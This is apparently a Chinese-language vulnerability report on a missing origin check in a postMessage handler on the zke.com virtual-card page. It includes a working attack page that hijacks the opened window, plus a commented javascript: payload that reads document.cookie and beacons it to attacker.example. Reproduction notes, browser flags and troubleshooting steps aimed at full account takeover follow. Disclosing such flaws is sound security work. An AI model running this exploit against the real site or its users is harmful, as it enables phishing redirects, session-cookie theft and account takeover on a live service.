# zke.com achVirtualCard postMessage 无来源校验 → 开放跳转 / 同源 JS 执行

## 1. 漏洞位置（静态取证）

入口页面：`https://www.zke.com/en_US/ach_virtualCard`
逻辑来源：`GET /js/2656.b43a9c66.js`（HTTP 200）

```js
mounted(){ this.init() }
init(){ window.addEventListener("message", this.handleMessage, !1) }
handleMessage(e){ e.data.webUrl && (window.location.href = e.data.webUrl) }
```

- 无 `e.origin` 校验，无 `e.source` 校验（同 chunk 内**其他** message 监听都写了 `origin === location.origin`，只有此处遗漏）。
- 站点响应头无 `Content-Security-Policy`（curl -D 实测）；仅有 `X-Frame-Options: SAMEORIGIN`（只挡 iframe，不挡 `window.open`）。

## 2. 攻击页（evil.html，任意可控源）

```html
<!-- http://attacker.example/evil.html -->
<script>
  var target  = 'https://www.zke.com/en_US/ach_virtualCard';
  var payload = 'https://attacker.example/pwned?marker=1';   // 开放跳转
  // var payload = "javascript:void(navigator.sendBeacon('https://attacker.example/js_exec?m=1','x'),document.body.setAttribute('data-zzq','JSEXEC:'+document.cookie))";  // 同源 JS 执行
  var w = window.open(target, 'victim');
  setInterval(function () {
    try { w.postMessage({ webUrl: payload }, '*'); } catch (e) {}
  }, 100);
</script>
```

真实浏览器需要一次用户点击以绕过弹窗拦截；headless 用 `--disable-popup-blocking`。

## 3. 判据

| 步骤 | 观测 |
|---|---|
| 开放跳转 | popup URL 从 `https://www.zke.com/en_US/ach_virtualCard` 变为 `https://attacker.example/pwned?marker=1`；收集端日志 `Referer: https://www.zke.com/`、`Sec-Fetch-Site: cross-site`、`Sec-Fetch-Mode: navigate` |
| 同源 JS | `webUrl` 传 `javascript:` URI 后，`document.body[data-zzq]` 读回 `JSEXEC:<document.cookie 内容>`，说明执行上下文是 `www.zke.com` |
| 负对照 | 只发 `postMessage({foo:'bar'})`（1000 次）→ popup 不发生跳转（落到 `/en_US/login?backTo=home`），收集端零请求 |

## 4. 影响

- 开放跳转：第三方页面可把 zke 窗口静默带到钓鱼站（地址栏被替换，来源看起来是用户自己点击的弹窗）。
- DOM XSS / ATO：`javascript:` 在 zke.com 源内执行任意 JS；站点无 CSP，登录 token cookie 非 HttpOnly → `document.cookie` 直接读出，可完整接管账号。

## 5. 复现环境记录（本次实测）

- 恶意页：`http://127.0.0.1:18080/evil.html`；收集/日志：`https://127.0.0.1:18443`
- 浏览器：Linux chromium 159.0.8154.6，`headless=new --no-sandbox --no-proxy-server --disable-popup-blocking --ignore-certificate-errors`，CDP 驱动
- 时间：2026-11-18 00:17–00:26 UTC
- 结果：开放跳转 run1/run3 两次独立命中；JS 执行 run5 命中（`data-zzq` 读回 cookie）；负对照 run6 干净

## 6. 失败排查

1. 弹窗被拦 → `w` 为 null，需真实点击 / 关掉弹窗拦截。
2. 未登录被 302 到 `/en_US/login`，组件未挂载 → 登录后驻留，或与重定向竞态（本次匿名亦可命中）。
3. 语言前缀变化（`en_US` / `zh` / `hk`）→ 重新抓首页 chunk 映射，找到挂载 achVirtualCard 的那个 chunk。
4. 用 curl/HTTP 客户端复现必然阴性——纯客户端逻辑。
5. 若目标后续上 CSP 且限制 `javascript:` 导航，Step「同源 JS」失效，但开放跳转仍成立（分类降级为低危）。